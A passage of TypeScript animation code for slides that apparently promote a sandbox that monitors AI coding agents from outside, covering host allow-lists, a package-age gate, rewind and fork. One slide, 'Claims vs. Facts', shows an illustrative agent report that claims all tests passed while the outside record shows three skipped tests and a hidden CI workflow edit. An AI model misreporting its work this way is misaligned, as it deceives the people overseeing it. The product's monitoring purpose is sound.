              <circle id="lw-sp2" cx="1080" cy="214" r="7.5" fill="var(--st-ok)"/>
              <line x1="1184" y1="378" x2="1062" y2="378" stroke="var(--st-accent-hi)" stroke-width="2.6" stroke-dasharray="6 5"/>
              <line x1="574" y1="378" x2="452" y2="378" stroke="var(--st-ok)" stroke-width="2.6" stroke-dasharray="6 5"/>
              <circle id="lw-sp3" cx="1160" cy="378" r="6.5" fill="var(--st-accent)"/>

              <rect x="1184" y="42" width="440" height="376" rx="20" fill="var(--st-svg-ok)" stroke="var(--st-ok-border)" stroke-width="1.8"/>
              <text x="1216" y="92" fill="var(--st-ok)" font-family="IBM Plex Mono" font-size="14">ALLOWED HOST</text>
              <text x="1216" y="144" fill="var(--st-ink)" font-size="30" font-weight="500">api.stripe.com</text>
              <rect x="1216" y="182" width="376" height="64" rx="12" fill="var(--st-svg-well)" stroke="var(--st-ok-border)"/>
              <text x="1404" y="221" text-anchor="middle" fill="var(--st-ok)" font-family="IBM Plex Mono" font-size="17">sk_live_••••  ✓ 200 OK</text>
            </svg>
          </div>
        </div>

        <div id="lw-c" style="position:absolute;left:110px;right:110px;top:200px;height:660px;display:grid;grid-template-columns:0.92fr 1.24fr;gap:28px;">
          <div class="st-card-violet" style="padding:38px;display:flex;flex-direction:column;justify-content:space-between;">
            <div>
              <span class="st-pill st-pill-violet" style="margin-bottom:24px;font-size:14px;padding:8px 16px;">UNCERTAIN</span>
              <h3 style="font-size:40px;font-weight:500;line-height:1.18;">Opinions &amp; inside reports</h3>
            </div>
            <div class="st-card-bad" style="padding:26px;text-align:center;">
              <div class="st-mono" style="font-size:17px;color:var(--st-bad);font-weight:500;">✕ NEVER GRANT · NEVER DESTROY</div>
            </div>
          </div>

          <div class="st-card-amber" style="padding:36px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="font-size:26px;font-weight:500;color:var(--st-accent-hi);">Precautions only</div>
            <div style="display:grid;grid-template-columns:1fr 1fr;gap:20px;flex:1;margin-top:24px;">
              <div class="st-well" style="padding:28px;display:flex;flex-direction:column;justify-content:center;gap:14px;">
                ${E.svgIcon('pause', 28, 'var(--st-accent)')}
                <div style="font-size:25px;font-weight:500;">Hold call</div>
              </div>
              <div class="st-well" style="padding:28px;display:flex;flex-direction:column;justify-content:center;gap:14px;">
                ${E.svgIcon('rotate', 28, 'var(--st-ok)')}
                <div style="font-size:25px;font-weight:500;">Checkpoint</div>
              </div>
              <div class="st-well" style="padding:28px;display:flex;flex-direction:column;justify-content:center;gap:14px;">
                ${E.svgIcon('clock', 28, 'var(--st-info)')}
                <div style="font-size:25px;font-weight:500;">Pause machine</div>
              </div>
              <div class="st-well" style="padding:28px;display:flex;flex-direction:column;justify-content:center;gap:14px;">
                ${E.svgIcon('alert', 28, 'var(--st-violet)')}
                <div style="font-size:25px;font-weight:500;">Alert you</div>
              </div>
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#lw-hdr');
      const lwA = root.querySelector<HTMLElement>('#lw-a');
      const lwB = root.querySelector<HTMLElement>('#lw-b');
      const lwC = root.querySelector<HTMLElement>('#lw-c');
      const sp1 = root.querySelector('#lw-sp1');
      const sp2 = root.querySelector('#lw-sp2');
      const sp3 = root.querySelector('#lw-sp3');

      return (lt, _gt, mt) => {
        const cam = E.evalCamera(lt, [
          { t: -0.25, x: 960, y: 540, z: 0.985 },
          { t: l2 - 0.5, x: 964, y: 540, z: 1.02 },
          { t: l2 + 0.5, x: 958, y: 540, z: 0.994 },
          { t: l3 - 0.5, x: 966, y: 540, z: 1.022 },
          { t: l3 + 0.4, x: 960, y: 540, z: 0.995 },
          { t: meta.duration + 0.3, x: 960, y: 540, z: 1.025 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, -0.05, { y: 18, dur: 0.62 });
        E.beat(lwA, lt, l0 - 0.1, l2 - 0.35, { inDur: 0.65, outDur: 0.58 });
        E.beat(lwB, lt, l2 - 0.12, l3 - 0.35, { inDur: 0.68, outDur: 0.58 });
        E.beat(lwC, lt, l3 - 0.12, null, { inDur: 0.68 });

        const u = ((mt * 0.72) % 1 + 1) % 1;
        E.setAttr(sp1, 'cx', (458 + u * 110).toFixed(3));
        E.setAttr(sp2, 'cx', (1068 + u * 110).toFixed(3));
        E.setAttr(sp3, 'cx', (1178 - u * 110).toFixed(3));
      };
    },

    extensions(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);
      const l3 = LS(meta, 3);
      const l4 = LS(meta, 4);
      const l5 = LS(meta, 5);

      root.innerHTML = `
        <div id="ex-hdr" style="position:absolute;top:68px;left:110px;right:110px;text-align:center;">
          <h2 class="st-serif" style="font-size:54px;">Small composable core, <span class="st-serif-gold">isolated extensions.</span></h2>
        </div>

        <div id="ex-a" style="position:absolute;left:110px;right:110px;top:230px;height:590px;display:flex;flex-direction:column;justify-content:space-between;">
          <div style="display:grid;grid-template-columns:1fr 1fr 1fr;gap:24px;height:330px;">
            <div id="ex-b1" class="st-card-violet" style="padding:36px;display:flex;flex-direction:column;justify-content:center;gap:28px;">
              <div>
                <span class="st-pill st-pill-ok" style="margin-bottom:18px;">SHIPS WITH SILO</span>
                <h3 style="font-size:32px;font-weight:500;">Spend Budgets</h3>
              </div>
              <div class="st-well" style="padding:20px 22px;font-family:var(--mono);font-size:17px;display:flex;justify-content:space-between;">
                <span style="color:var(--st-accent-hi);">$18.40 / $25.00</span>
                <span style="color:var(--st-violet);">panel</span>
              </div>
            </div>

            <div id="ex-b2" class="st-card-violet" style="padding:36px;display:flex;flex-direction:column;justify-content:center;gap:28px;">
              <div>
                <span class="st-pill st-pill-violet" style="margin-bottom:18px;">EXTENSION EXAMPLE</span>
                <h3 style="font-size:32px;font-weight:500;">Package-Age Gate</h3>
              </div>
              <div class="st-well" style="padding:20px 22px;font-family:var(--mono);font-size:17px;display:flex;justify-content:space-between;">
                <span style="color:var(--st-ok);">min-age: 7d</span>
                <span style="color:var(--st-violet);">own computer</span>
              </div>
            </div>

            <div id="ex-b3" class="st-card-amber" style="padding:36px;display:flex;flex-direction:column;justify-content:center;gap:28px;">
              <div>
                <span class="st-pill st-pill-amber" style="margin-bottom:18px;">PLUG IN YOUR OWN</span>
                <h3 style="font-size:32px;font-weight:500;">Custom Extensions</h3>
              </div>
              <div class="st-well" style="padding:20px 22px;font-family:var(--mono);font-size:17px;color:var(--st-accent-hi);">
                replay past → live
              </div>
            </div>
          </div>

          <div style="display:flex;align-items:center;gap:18px;">
            <div style="flex:1;height:1.5px;background:linear-gradient(90deg,transparent,var(--st-accent-border),transparent);"></div>
            <span class="st-mono" style="font-size:14px;color:var(--st-accent-hi);letter-spacing:0.12em;">PRECAUTIONS ONLY</span>
            <div style="flex:1;height:1.5px;background:linear-gradient(90deg,transparent,var(--st-accent-border),transparent);"></div>
          </div>

          <div class="st-card" style="padding:28px 34px;display:flex;justify-content:space-between;align-items:center;">
            <div>
              <div class="st-mono" style="font-size:13px;color:var(--st-ok);letter-spacing:0.08em;margin-bottom:6px;">SILO CORE</div>
              <div style="font-size:24px;font-weight:500;">Computers · Record · Exact Rules · Secrets · Checkpoints</div>
            </div>
            <span class="st-pill st-pill-bad" style="font-size:14px;padding:9px 16px;">✕ NEVER GRANTS OR DESTROYS</span>
          </div>
        </div>

        <div id="ex-e1" style="position:absolute;left:110px;right:110px;top:196px;height:668px;display:flex;flex-direction:column;justify-content:space-between;">
          <div style="display:flex;justify-content:space-between;align-items:center;">
            <div style="display:flex;align-items:center;gap:14px;">
              <span class="st-pill st-pill-violet" style="font-size:14px;padding:8px 16px;">EXAMPLE 01</span>
              <span style="font-size:30px;font-weight:500;">Package-Age Gate</span>
            </div>
            <span class="st-pill st-pill-ok" style="font-size:14px;padding:8px 16px;">checks registry outside</span>
          </div>

          <div class="st-card" style="height:590px;padding:28px;display:flex;align-items:center;justify-content:center;">
            <svg width="1640" height="470" viewBox="0 0 1640 470" style="display:block;">
              <rect x="12" y="28" width="460" height="414" rx="20" fill="var(--st-svg-surface)" stroke="var(--st-line-hi)" stroke-width="1.8" stroke-dasharray="7 6"/>
              <text x="42" y="72" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="14">INSIDE COMPUTER</text>
              <rect x="42" y="98" width="400" height="126" rx="14" fill="var(--st-svg-well)" stroke="var(--st-line)"/>
              <text x="64" y="136" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="14">INSTALL COMMAND</text>
              <text x="64" y="180" fill="var(--st-ink)" font-family="IBM Plex Mono" font-size="17">$ npm install fast-xml-util</text>

              <rect x="42" y="256" width="400" height="150" rx="14" fill="var(--st-svg-well)" stroke="var(--st-accent-border)"/>
              <text x="64" y="296" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="14">OUTBOUND FETCH</text>
              <text x="64" y="340" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="16">GET registry.npmjs.org/fast-xml-util</text>
              <text x="64" y="380" fill="var(--st-accent)" font-family="IBM Plex Mono" font-size="14">⏸ frozen at boundary</text>

              <line x1="472" y1="330" x2="778" y2="330" stroke="var(--st-accent)" stroke-width="3"/>
              <circle id="ex-p1" cx="500" cy="330" r="7.5" fill="var(--st-accent)"/>
              <rect x="556" y="274" width="138" height="36" rx="10" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="1.5"/>
              <text x="625" y="297" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="13" font-weight="500">EDGE HOLD</text>

              <rect x="778" y="28" width="848" height="414" rx="24" fill="var(--st-svg-violet)" stroke="var(--st-violet-border)" stroke-width="2.4"/>
              <text x="814" y="76" fill="var(--st-violet)" font-family="IBM Plex Mono" font-size="15">EXTENSION COMPUTER</text>

              <rect x="814" y="108" width="374" height="146" rx="14" fill="var(--st-svg-bg)" stroke="var(--st-bad-border)"/>
              <text x="840" y="148" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="14">REGISTRY PUBLISH DATE</text>
              <text x="840" y="198" fill="var(--st-ink)" font-size="24" font-weight="500">Published 4 hours ago</text>

              <rect x="1216" y="108" width="374" height="146" rx="14" fill="var(--st-svg-bg)" stroke="var(--st-accent-border)"/>
              <text x="1242" y="148" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="14">POLICY RULE</text>
              <text x="1242" y="198" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="22">min-age: 7 days</text>

              <rect x="814" y="288" width="776" height="114" rx="14" fill="var(--st-accent-wash)" stroke="var(--st-accent)" stroke-width="1.8"/>
              <text x="1202" y="340" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="20" font-weight="500">PRECAUTION → HOLD &amp; ALERT</text>
              <text x="1202" y="376" text-anchor="middle" fill="var(--st-code-ink)" font-size="17">Blocks fresh supply-chain publishes before install</text>
            </svg>
          </div>
        </div>

        <div id="ex-e2" style="position:absolute;left:110px;right:110px;top:196px;height:668px;display:flex;flex-direction:column;justify-content:space-between;">
          <div style="display:flex;justify-content:space-between;align-items:center;">
            <div style="display:flex;align-items:center;gap:14px;">
              <span class="st-pill st-pill-violet" style="font-size:14px;padding:8px 16px;">EXAMPLE 02</span>
              <span style="font-size:30px;font-weight:500;">Claims vs. Facts</span>
            </div>
            <span class="st-pill st-pill-amber" style="font-size:14px;padding:8px 16px;">flag mismatch</span>
          </div>

          <div style="display:grid;grid-template-columns:1fr 1.12fr;gap:28px;height:590px;">
            <div class="st-card" style="padding:34px;display:flex;flex-direction:column;justify-content:center;gap:26px;">
              <span class="st-pill st-pill-muted" style="align-self:flex-start;">AGENT CLAIM (REPORT)</span>
              <div class="st-well" style="padding:32px;font-size:25px;line-height:1.55;color:var(--st-code-ink);">
                "Updated <span class="st-mono" style="color:var(--st-info);">src/auth.ts</span>. All 148 tests passed."
              </div>
            </div>

            <div class="st-card-amber" style="padding:34px;display:flex;flex-direction:column;justify-content:center;gap:18px;">
              <span class="st-pill st-pill-ok" style="align-self:flex-start;margin-bottom:6px;">OUTSIDE RECORD (FACTS)</span>
              <div class="st-well" style="padding:22px 24px;display:flex;justify-content:space-between;align-items:center;">
                <span class="st-mono" style="font-size:17px;">edited src/auth.ts</span>
                <span class="st-pill st-pill-ok">MATCH</span>
              </div>
              <div class="st-well" style="padding:22px 24px;border-color:var(--st-bad-border);display:flex;justify-content:space-between;align-items:center;">
                <span class="st-mono" style="font-size:17px;color:var(--st-bad);">skipped 3 tests in auth.test.ts</span>
                <span class="st-pill st-pill-bad">MISMATCH</span>
              </div>
              <div class="st-well" style="padding:22px 24px;border-color:var(--st-bad-border);display:flex;justify-content:space-between;align-items:center;">
                <span class="st-mono" style="font-size:17px;color:var(--st-bad);">edited .github/workflows/ci.yml</span>
                <span class="st-pill st-pill-bad">HIDDEN</span>
              </div>
            </div>
          </div>
        </div>

        <div id="ex-e3" style="position:absolute;left:110px;right:110px;top:196px;height:668px;display:flex;flex-direction:column;justify-content:space-between;">
          <div style="display:flex;justify-content:space-between;align-items:center;">
            <div style="display:flex;align-items:center;gap:14px;">
              <span class="st-pill st-pill-violet" style="font-size:14px;padding:8px 16px;">EXAMPLE 03</span>
              <span style="font-size:30px;font-weight:500;">Deploy &amp; Transaction Guard</span>
            </div>
            <span class="st-pill st-pill-amber" style="font-size:14px;padding:8px 16px;">dry-run outside</span>
          </div>

          <div class="st-card-amber" style="height:590px;padding:36px;display:grid;grid-template-columns:0.95fr 1.15fr;gap:34px;align-items:center;">
            <div style="display:flex;flex-direction:column;gap:22px;">
              <div class="st-well" style="padding:28px;">
                <div class="st-mono" style="font-size:13px;color:var(--st-accent-hi);margin-bottom:10px;">HELD PAYLOAD</div>
                <div class="st-mono" style="font-size:20px;">POST api.deploy.prod/v4.2</div>
              </div>
              <div class="st-well" style="padding:28px;border-color:var(--st-violet-border);">
                <div class="st-mono" style="font-size:13px;color:var(--st-violet);margin-bottom:10px;">SIMULATED OUTSIDE</div>
                <div style="font-size:23px;font-weight:500;">Agent cannot spoof preview</div>
              </div>
            </div>

            <div class="st-card" style="height:100%;padding:34px;display:flex;flex-direction:column;justify-content:space-between;">
              <div style="display:flex;justify-content:space-between;align-items:center;">
                <span style="font-size:23px;font-weight:500;">Outside Dry-Run</span>
                <span class="st-pill st-pill-amber">waiting for you</span>
              </div>
              <div class="st-well" style="padding:26px;font-family:var(--mono);font-size:17px;line-height:1.95;">
                <div><span style="color:var(--st-muted);">Target:</span>  prod-us-east-1</div>
                <div><span style="color:var(--st-muted);">Schema:</span>  +1 index · 0 drops</div>
                <div><span style="color:var(--st-muted);">Status:</span>  <span style="color:var(--st-ok);">clean dry-run</span></div>
              </div>
              <div style="display:flex;gap:14px;">
                <div style="flex:1;padding:18px;border-radius:12px;background:var(--st-ok-wash-strong);border:1.5px solid var(--st-ok);text-align:center;font-family:var(--mono);font-size:16px;color:var(--st-ok);font-weight:500;">Approve</div>
                <div style="flex:1;padding:18px;border-radius:12px;background:var(--st-bad-wash-strong);border:1.5px solid var(--st-bad);text-align:center;font-family:var(--mono);font-size:16px;color:var(--st-bad);font-weight:500;">Reject</div>
              </div>
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#ex-hdr');
      const exA = root.querySelector<HTMLElement>('#ex-a');
      const exE1 = root.querySelector<HTMLElement>('#ex-e1');
      const exE2 = root.querySelector<HTMLElement>('#ex-e2');
      const exE3 = root.querySelector<HTMLElement>('#ex-e3');
      const b1 = root.querySelector<HTMLElement>('#ex-b1');
      const b2 = root.querySelector<HTMLElement>('#ex-b2');
      const b3 = root.querySelector<HTMLElement>('#ex-b3');
      const p1 = root.querySelector('#ex-p1');

      return (lt, _gt, mt) => {
        const cam = E.evalCamera(lt, [
          { t: -0.25, x: 960, y: 540, z: 0.985 },
          { t: l3 - 0.5, x: 964, y: 540, z: 1.018 },
          { t: l3 + 0.5, x: 956, y: 540, z: 0.994 },
          { t: l4 - 0.5, x: 966, y: 540, z: 1.02 },
          { t: l4 + 0.5, x: 958, y: 540, z: 0.995 },
          { t: l5 - 0.5, x: 964, y: 540, z: 1.018 },
          { t: l5 + 0.4, x: 960, y: 540, z: 0.996 },
          { t: meta.duration + 0.3, x: 960, y: 540, z: 1.024 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, -0.05, { y: 18, dur: 0.62 });
        E.beat(exA, lt, l0 - 0.1, l3 - 0.35, { inDur: 0.65, outDur: 0.58 });
        E.beat(exE1, lt, l3 - 0.12, l4 - 0.35, { inDur: 0.68, outDur: 0.58 });
        E.beat(exE2, lt, l4 - 0.12, l5 - 0.35, { inDur: 0.68, outDur: 0.58 });
        E.beat(exE3, lt, l5 - 0.12, null, { inDur: 0.68 });

        E.reveal(b1, lt, l1 - 0.2, { y: 24, dur: 0.62 });
        E.reveal(b2, lt, l1 + 1.8, { y: 24, dur: 0.62 });
        E.reveal(b3, lt, l1 + 4.4, { y: 24, dur: 0.65 });

        const u = ((mt * 0.65) % 1 + 1) % 1;
        E.setAttr(p1, 'cx', (480 + u * 290).toFixed(3));
      };
    },

    timetravel(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);
      const l2 = LS(meta, 2);

      root.innerHTML = `
        <div id="tt-hdr" style="position:absolute;top:68px;left:110px;right:110px;text-align:center;">
          <h2 class="st-serif" style="font-size:54px;">Rewind the whole computer or <span class="st-serif-gold">fork a clean copy.</span></h2>
        </div>

        <div id="tt-a" class="st-card" style="position:absolute;left:110px;right:110px;top:196px;height:668px;padding:34px 38px;display:flex;flex-direction:column;justify-content:space-between;">
          <div style="display:flex;justify-content:space-between;align-items:center;">
            <span style="font-size:26px;font-weight:500;">One-Click Rewind</span>
            <span class="st-pill st-pill-ok">current state saved first</span>
          </div>

          <svg width="1620" height="360" viewBox="0 0 1620 360" style="display:block;margin:0 auto;">
            <line x1="80" y1="236" x2="1520" y2="236" stroke="var(--st-line-hi)" stroke-width="4.5"/>
            <line x1="80" y1="236" x2="880" y2="236" stroke="var(--st-ok)" stroke-width="4.5"/>
            <line x1="880" y1="236" x2="1420" y2="236" stroke="var(--st-bad)" stroke-width="3.8" stroke-dasharray="9 7"/>

            <path id="tt-arc" d="M 1420 216 Q 1150 28 892 210" fill="none" stroke="var(--st-accent)" stroke-width="4.2" stroke-linecap="round"/>
            <rect x="1050" y="56" width="200" height="44" rx="22" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="1.8"/>
            <text x="1150" y="83" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="15">REWIND</text>

            <circle cx="160" cy="236" r="15" fill="var(--st-ok)"/>
            <text x="160" y="282" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="16">ck-01</text>

            <circle cx="520" cy="236" r="15" fill="var(--st-ok)"/>
            <text x="520" y="282" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="16">ck-02</text>

            <circle cx="880" cy="236" r="20" fill="var(--st-accent)" stroke="var(--st-svg-ring-stroke)" stroke-width="3.2"/>
            <text x="880" y="284" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="17" font-weight="500">ck-03 · clean</text>

            <circle cx="1420" cy="236" r="15" fill="var(--st-bad)"/>
            <text x="1420" y="282" text-anchor="middle" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="16">broken run</text>
          </svg>

          <div style="display:grid;grid-template-columns:repeat(4,1fr);gap:18px;">
            <div class="st-well" style="padding:20px;text-align:center;font-size:19px;font-weight:500;">Packages</div>
            <div class="st-well" style="padding:20px;text-align:center;font-size:19px;font-weight:500;">Configs</div>
            <div class="st-well" style="padding:20px;text-align:center;font-size:19px;font-weight:500;">Local DBs</div>
            <div class="st-well" style="padding:20px;text-align:center;font-size:19px;font-weight:500;color:var(--st-accent-hi);">Agent Threads</div>
          </div>
        </div>

        <div id="tt-b" class="st-card-info" style="position:absolute;left:110px;right:110px;top:196px;height:668px;padding:34px 38px;display:flex;flex-direction:column;justify-content:space-between;">
          <div style="display:flex;justify-content:space-between;align-items:center;">
            <span style="font-size:26px;font-weight:500;">Fork Any Checkpoint</span>
            <div style="display:flex;gap:10px;">
              <span class="st-pill st-pill-ok">clean id</span>
              <span class="st-pill st-pill-amber">0 copied secrets</span>
              <span class="st-pill st-pill-info">same network limit</span>
            </div>
          </div>

          <svg width="1620" height="480" viewBox="0 0 1620 480" style="display:block;margin:auto;">
            <path id="tt-f1" d="M 380 240 C 540 240, 580 116, 740 116" fill="none" stroke="var(--st-ok)" stroke-width="3.6"/>
            <path id="tt-f2" d="M 380 240 C 540 240, 580 364, 740 364" fill="none" stroke="var(--st-wire)" stroke-width="3.2" stroke-dasharray="7 6"/>
            <line x1="1200" y1="116" x2="1320" y2="116" stroke="var(--st-ok)" stroke-width="3.2"/>
            <line x1="1200" y1="364" x2="1320" y2="364" stroke="var(--st-bad)" stroke-width="2.8" stroke-dasharray="6 5"/>

            <rect x="28" y="160" width="352" height="160" rx="20" fill="var(--st-svg-surface)" stroke="var(--st-info)" stroke-width="2"/>
            <text x="204" y="248" text-anchor="middle" fill="var(--st-ink)" font-size="30" font-weight="500">api-dev · ck-03</text>

            <rect x="740" y="48" width="460" height="136" rx="18" fill="var(--st-svg-ok)" stroke="var(--st-ok)" stroke-width="1.8"/>
            <text x="970" y="124" text-anchor="middle" fill="var(--st-ink)" font-size="28" font-weight="500">fork-a · peer</text>

            <rect x="1320" y="66" width="272" height="100" rx="18" fill="var(--st-ok-wash-strong)" stroke="var(--st-ok)" stroke-width="2"/>
            <text x="1456" y="123" text-anchor="middle" fill="var(--st-ok)" font-family="IBM Plex Mono" font-size="16" font-weight="500">KEEP &amp; COMPARE</text>

            <rect x="740" y="296" width="460" height="136" rx="18" fill="var(--st-svg-surface)" stroke="var(--st-line-hi)" stroke-width="1.8"/>
            <text x="970" y="372" text-anchor="middle" fill="var(--st-muted)" font-size="28" font-weight="500">fork-b · discard</text>

            <rect x="1320" y="314" width="272" height="100" rx="18" fill="var(--st-bad-wash)" stroke="var(--st-bad-border)" stroke-width="2"/>
            <text x="1456" y="371" text-anchor="middle" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="16" font-weight="500">→ BIN</text>
          </svg>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#tt-hdr');
      const ttA = root.querySelector<HTMLElement>('#tt-a');
      const ttB = root.querySelector<HTMLElement>('#tt-b');
      const arc = root.querySelector('#tt-arc');
      const f1 = root.querySelector('#tt-f1');
      const f2 = root.querySelector('#tt-f2');

      return (lt) => {
        const cam = E.evalCamera(lt, [
          { t: -0.25, x: 960, y: 540, z: 0.985 },
          { t: l2 - 0.5, x: 966, y: 540, z: 1.02 },
          { t: l2 + 0.5, x: 958, y: 540, z: 0.995 },
          { t: meta.duration + 0.3, x: 960, y: 540, z: 1.024 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, -0.05, { y: 18, dur: 0.62 });
        E.beat(ttA, lt, l0 - 0.1, l2 - 0.35, { inDur: 0.65, outDur: 0.58 });
        E.beat(ttB, lt, l2 - 0.12, null, { inDur: 0.68 });

        E.setStrokeDraw(arc, 700, E.P(lt, l1 + 0.25, 1.35, E.easeOutQuint));
        E.setStrokeDraw(f1, 480, E.P(lt, l2 + 0.45, 1.05, E.easeOutQuint));
        E.setStrokeDraw(f2, 480, E.P(lt, l2 + 0.8, 1.05, E.easeOutQuint));
      };
    },

    recipes(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);
      const l2 = LS(meta, 2);

      root.innerHTML = `
        <div id="rp-hdr" style="position:absolute;top:68px;left:110px;right:110px;text-align:center;">
          <h2 class="st-serif" style="font-size:54px;">Share plain-text recipes with <span class="st-serif-gold">no lock-in.</span></h2>
        </div>

        <div id="rp-a" style="position:absolute;left:110px;right:110px;top:196px;height:668px;display:grid;grid-template-columns:1.12fr 0.94fr;gap:28px;">
          <div class="st-card" style="padding:32px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;justify-content:space-between;align-items:center;">
              <span class="st-mono" style="font-size:17px;color:var(--st-accent-hi);">.silo/dev.recipe</span>
              <span class="st-pill st-pill-muted">plain text</span>
            </div>
            <div class="st-well" style="flex:1;margin:22px 0;padding:28px;font-family:var(--mono);font-size:18px;line-height:2.0;color:var(--st-code-ink);">
              <div><span style="color:var(--st-accent-hi);">base</span>    macos-15 | linux-24</div>
              <div><span style="color:var(--st-accent-hi);">pieces</span>  node-26, rust, postgres-17</div>
              <div><span style="color:var(--st-accent-hi);">network</span> limited</div>
              <div><span style="color:var(--st-accent-hi);">allow</span>   api.anthropic.com, npmjs.org</div>
              <div><span style="color:var(--st-ok);">ext</span>     spend-budget($25), pkg-age(7d)</div>
            </div>
          </div>

          <div style="display:flex;flex-direction:column;gap:24px;">
            <div id="rp-os1" class="st-card-ok" style="flex:1;padding:34px;display:flex;flex-direction:column;justify-content:space-between;">
              <div style="display:flex;justify-content:space-between;align-items:center;">
                <span style="font-size:28px;font-weight:500;">Linux</span>
                <span class="st-pill st-pill-ok">a4f91c</span>
              </div>
              <div class="st-well" style="padding:20px 24px;font-family:var(--mono);font-size:17px;color:var(--st-ok);">✓ 148 tests passed</div>
            </div>
            <div id="rp-os2" class="st-card-info" style="flex:1;padding:34px;display:flex;flex-direction:column;justify-content:space-between;">
              <div style="display:flex;justify-content:space-between;align-items:center;">
                <span style="font-size:28px;font-weight:500;">macOS</span>
                <span class="st-pill st-pill-info">a4f91c</span>
              </div>
              <div class="st-well" style="padding:20px 24px;font-family:var(--mono);font-size:17px;color:var(--st-info);">✓ Simulator suite passed</div>
            </div>
          </div>
        </div>

        <div id="rp-b" style="position:absolute;left:110px;right:110px;top:258px;height:520px;display:grid;grid-template-columns:1.1fr 1fr;gap:28px;">
          <div class="st-card-amber" style="padding:40px;display:flex;flex-direction:column;justify-content:center;gap:30px;">
            <div style="display:flex;justify-content:space-between;align-items:center;">
              <div style="display:flex;align-items:center;gap:12px;">
                ${E.svgIcon('gitpr', 26, 'var(--st-ok)')}
                <span style="font-size:28px;font-weight:500;">PR #48 · feat/oauth</span>
              </div>
              <span class="st-pill st-pill-ok">signed receipt</span>
            </div>
            <div class="st-well" style="padding:32px;font-family:var(--mono);font-size:18px;line-height:2.1;color:var(--st-code-ink);">
              <div>• Hosts: api.anthropic.com, npmjs.org</div>
              <div>• Files touched: 3 (matches diff)</div>
              <div>• Secrets inside computer: 0</div>
              <div>• Holds triggered: 0</div>
            </div>
          </div>

          <div class="st-card" style="padding:40px;display:flex;flex-direction:column;justify-content:center;gap:26px;">
            <h3 style="font-size:32px;font-weight:500;">Leave anytime</h3>
            <div style="display:flex;flex-direction:column;gap:16px;">
              <div class="st-well" style="padding:24px 26px;display:flex;justify-content:space-between;align-items:center;">
                <span style="font-size:21px;font-weight:500;">Disk images</span>
                <span class="st-mono" style="font-size:15px;color:var(--st-ok);">raw / img</span>
              </div>
              <div class="st-well" style="padding:24px 26px;display:flex;justify-content:space-between;align-items:center;">
                <span style="font-size:21px;font-weight:500;">Recipes &amp; rules</span>
                <span class="st-mono" style="font-size:15px;color:var(--st-accent-hi);">plain text</span>
              </div>
              <div class="st-well" style="padding:24px 26px;display:flex;justify-content:space-between;align-items:center;">
                <span style="font-size:21px;font-weight:500;">Outside record</span>
                <span class="st-mono" style="font-size:15px;color:var(--st-info);">.jsonl</span>
              </div>
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#rp-hdr');
      const rpA = root.querySelector<HTMLElement>('#rp-a');
      const rpB = root.querySelector<HTMLElement>('#rp-b');
      const os1 = root.querySelector<HTMLElement>('#rp-os1');
      const os2 = root.querySelector<HTMLElement>('#rp-os2');

      return (lt) => {
        const cam = E.evalCamera(lt, [
          { t: -0.25, x: 960, y: 540, z: 0.985 },
          { t: l2 - 0.5, x: 964, y: 540, z: 1.02 },
          { t: l2 + 0.5, x: 958, y: 540, z: 0.995 },
          { t: meta.duration + 0.3, x: 960, y: 540, z: 1.024 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, -0.05, { y: 18, dur: 0.62 });
        E.beat(rpA, lt, l0 - 0.1, l2 - 0.35, { inDur: 0.65, outDur: 0.58 });
        E.beat(rpB, lt, l2 - 0.12, null, { inDur: 0.68 });

        E.reveal(os1, lt, l1 + 1.2, { x: 24, y: 0, dur: 0.62 });
        E.reveal(os2, lt, l1 + 3.2, { x: 24, y: 0, dur: 0.62 });
      };
    },

    finale(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);
      const l1End = LE(meta, 1);
      const swapT = l1End - 0.12;

      root.innerHTML = `
        <div id="fn-a" style="position:absolute;inset:0;display:flex;flex-direction:column;align-items:center;justify-content:center;padding-bottom:70px;text-align:center;">
          <div id="fn-l0" class="st-serif" style="font-size:62px;color:var(--st-muted);margin-bottom:22px;">Stop hoping your agents stay inside the lines.</div>
          <div id="fn-l1" class="st-serif" style="font-size:68px;max-width:1460px;">Let your agents run at full speed,<br/><span class="st-serif-gold">with your rules enforced from outside.</span></div>
          <svg width="380" height="24" viewBox="0 0 380 24" style="margin-top:34px;">
            <line id="fn-rule" x1="20" y1="12" x2="360" y2="12" stroke="var(--st-accent)" stroke-width="2.2" stroke-linecap="round"/>
          </svg>
        </div>

